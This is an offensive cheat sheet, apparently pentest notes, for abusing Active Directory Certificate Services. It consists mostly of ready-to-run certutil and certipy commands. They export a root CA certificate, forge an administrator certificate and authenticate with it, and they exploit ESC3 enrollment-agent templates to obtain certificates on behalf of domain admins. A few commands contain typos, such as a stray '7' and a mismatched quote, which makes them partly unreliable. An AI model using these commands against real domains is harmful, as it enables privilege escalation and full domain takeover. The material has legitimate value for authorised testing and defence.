
- Check for custom certificate templates

# Cert Store

```
certutil -store my
``` 

- Check for Root Certificate Authority CA in Store

If exists:

Export:

```
certutil -exportPFX "Certificate-LTD-CA" ca.pfx
```

- These Cert allows the creation of certifications for any template and user to grant administrator access. 

Create new admin cert:

```
certipy-ad forge -ca-pfx 'ca.pfx' -upn administrator@<DOMAIN>
```

Login with new admin cert:

``` 
certipy auth -pfx administrator_forged.pfx
``` 

# ESC3

- Check for: Authorized Signatures Required > 0
- Also for: need an enrollment agent


``` 
certipy-ad req -u "<USER>@<DOMAIN>" -p "<PASS>" -dc-ip "<DC_IP>" -target "<FQDN>" -ca "Certificate-LTD-CA" -template "Delegated-CRA"7

certipy req -u "$USER@$DOMAIN" -p "$PASSWORD" -dc-ip "$DC_IP" -target "$ADCS_HOST" -ca 'ca_name' -template 'User' -on-behalf-of 'domain\domain admin' -pfx 'user.pfx'
certipy-ad req -u "<USER>@<DOMAIN>" -p "<PASSWORD>" -dc-ip <DC_IP> -target "<FQDN>" -ca 'Certificate-LTD-CA' -template 'SignedUser' -on-behalf-of '<OWNED_USER>' -pfx '<CERT_NAME>'

# Auth with new cert
certipy-ad auth -pfx '<CERT_FILE>' -<DOMAIN>'

``` 